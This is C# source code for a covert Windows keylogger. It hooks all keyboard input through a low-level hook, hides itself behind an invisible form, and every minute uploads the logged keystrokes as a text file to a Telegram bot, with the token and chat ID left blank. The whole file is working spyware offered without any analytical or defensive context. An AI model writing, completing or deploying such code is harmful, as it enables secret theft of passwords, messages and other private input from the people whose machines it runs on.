using System.Diagnostics;
using System;
using System.Runtime.InteropServices;
using System.Windows.Forms;
using System.Security.Cryptography;
using System.Text;
class KeyLogg
{
    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);


    private static System.Timers.Timer timer = new System.Timers.Timer(60 * 1000);

    /*
        public static System.Text.StringBuilder _sb;
    */
    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x0100;

    private const int WM_KEYUP = 0x0101;

    private static IntPtr _hookID = IntPtr.Zero;

    private static LowLevelKeyboardProc _proc = HookCallback;

    [DllImport("user32.dll", SetLastError = false)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);
    [DllImport("user32.dll", SetLastError = false)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);
    [DllImport("user32.dll", SetLastError = false)]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll", SetLastError = false)]
    private static extern int ToUnicode(
        uint wVirtKey,
        uint wScanCode,
        byte[] lpKeyState,
        System.Text.StringBuilder pwszBuff,
        int cchBuff,
        uint wFlags
    );
    [DllImport("user32.dll")]
    private static extern bool GetKeyboardState(byte[] lpKeyState);

    [DllImport("user32.dll")]
    private static extern uint MapVirtualKey(uint uCode, uint uMapType);

    private static System.Text.StringBuilder sb = new System.Text.StringBuilder(3600);

    private static void Main()
    {
        _hookID = setHook(_proc);


        Console.CancelKeyPress += (s, e) =>
        {
            //Console.WriteLine("Ending program");
            Environment.Exit(0);
        };


        //Console.WriteLine("Before Timer");
        timer.Elapsed += async (s, e) =>
        {
            {
                //Console.WriteLine("Tick timer");
           
                await KeyLogg.SendFile.sendDocument();
                
            };
        };
        timer.AutoReset = true;
        timer.Enabled = true;

        var dummyForm = new Form { ShowInTaskbar = false, Opacity = 0 };
        Application.Run(dummyForm);
    }

    private static IntPtr setHook(LowLevelKeyboardProc proc)
    {
        return SetWindowsHookEx(WH_KEYBOARD_LL, proc, IntPtr.Zero, 0);
    }

    static private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        bool keyDown = (wParam == (IntPtr)WM_KEYDOWN) ? true : false;
        bool keyUp = (wParam == (IntPtr)WM_KEYUP) ? true : false;

        if (nCode >= 0)
        {
            int vkCode = Marshal.ReadInt32(lParam);
            Keys key = (Keys)vkCode;
            /*
            Console.Write($"{key} ");
            */

            if (keyDown)
            {
                sb.Append($"[D:{key}]");
            }
            else if (keyUp)
            {
                sb.Append($"[U:{key}]");
            }
            //Console.WriteLine(sb.ToString());


        }
        return CallNextHookEx(_hookID, nCode, wParam, lParam);
    }

    public class SendFile
    {
        const string token = "";
        const string chatId = "";
        const string urlMessage = $"https://api.telegram.org/bot{token}/sendMessage";
        const string urlDocument = $"https://api.telegram.org/bot{token}/sendDocument";


        public static async Task sendDocument()
        {
            //Console.WriteLine("Sending document");
            using var client = new HttpClient();
            using MultipartFormDataContent form = new MultipartFormDataContent();


            var content = new StringContent(sb.ToString(), Encoding.UTF8, "text/plain");
            form.Add(content, "document", "log.txt");
            form.Add(new StringContent(chatId), "chat_id");

            var response = await client.PostAsync(urlDocument, form);
            string result = await response.Content.ReadAsStringAsync();

            //System.Console.WriteLine("Result of posted document: "+result);
            sb.Clear();

        }
    }
}
